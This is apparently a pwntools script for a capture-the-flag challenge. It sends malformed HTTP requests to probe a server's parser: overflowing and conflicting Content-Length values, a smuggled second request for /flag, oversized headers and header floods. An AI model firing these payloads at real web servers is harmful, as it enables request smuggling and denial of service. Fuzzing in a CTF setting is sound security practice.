#!/usr/bin/env python3
from pwn import *

context.log_level = 'error'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def test(data, desc):
    print(f"\n{desc}:")
    try:
        io = remote(HOST, PORT, level='error')
        io.send(data)
        response = io.recvall(timeout=2)
        io.close()
        if response:
            if b"200" in response or b"flag" in response.lower() or len(response) > 500:
                print(f"  [!] INTERESTING: {response[:500]}")
            else:
                status = response.split(b'\r\n')[0] if b'\r\n' in response else response[:50]
                print(f"  {status}")
        else:
            print(f"  No response")
    except Exception as e:
        print(f"  Error: {str(e)[:100]}")

# Integer overflow attempts
test(b"POST / HTTP/1.1\r\nHost: test\r\nContent-Length: 99999999999999999999\r\n\r\n", 
     "Huge Content-Length")
test(b"POST / HTTP/1.1\r\nHost: test\r\nContent-Length: -1\r\n\r\n", 
     "Negative Content-Length")
test(b"POST / HTTP/1.1\r\nHost: test\r\nContent-Length: 2147483647\r\n\r\n", 
     "Max int32 Content-Length")
test(b"POST / HTTP/1.1\r\nHost: test\r\nContent-Length: 0xFFFFFFFF\r\n\r\n", 
     "Hex Content-Length")

# Multiple conflicting headers
test(b"GET / HTTP/1.1\r\nHost: test1\r\nHost: test2\r\n\r\n",
     "Multiple Host headers")
test(b"POST / HTTP/1.1\r\nHost: test\r\nContent-Length: 10\r\nContent-Length: 5\r\n\r\n12345",
     "Multiple Content-Length")

# CRLF injection
test(b"GET / HTTP/1.1\r\nHost: test\r\nX-Header: value\r\n\r\nGET /flag HTTP/1.1\r\n\r\n",
     "CRLF injection attempt")

# Line folding (obsolete HTTP feature)
test(b"GET / HTTP/1.1\r\nHost: test\r\nX-Custom:\r\n value\r\n\r\n",
     "Line folding")

# Request without Host header (required in HTTP/1.1)
test(b"GET / HTTP/1.1\r\n\r\n",
     "No Host header")

# HTTP/1.0 (doesn't require Host)
test(b"GET / HTTP/1.0\r\n\r\n",
     "HTTP/1.0")
test(b"GET /flag HTTP/1.0\r\n\r\n",
     "HTTP/1.0 /flag")
test(b"GET /tiny HTTP/1.0\r\n\r\n",
     "HTTP/1.0 /tiny")

# Very long header name
test(b"GET / HTTP/1.1\r\n" + b"A"*10000 + b": value\r\nHost: test\r\n\r\n",
     "Very long header name")

# Very long header value
test(b"GET / HTTP/1.1\r\nHost: test\r\nX-Long: " + b"A"*100000 + b"\r\n\r\n",
     "Very long header value")

# Many header lines
headers = b"GET / HTTP/1.1\r\nHost: test\r\n"
for i in range(10000):
    headers += f"X-{i}: val\r\n".encode()
headers += b"\r\n"
test(headers, "10000 header lines")

# Tab instead of space
test(b"GET\t/\tHTTP/1.1\r\nHost: test\r\n\r\n",
     "Tab instead of space")

# Multiple spaces
test(b"GET  /  HTTP/1.1\r\nHost: test\r\n\r\n",
     "Multiple spaces")

# Non-standard line endings
test(b"GET / HTTP/1.1\nHost: test\n\n",
     "LF only (no CR)")
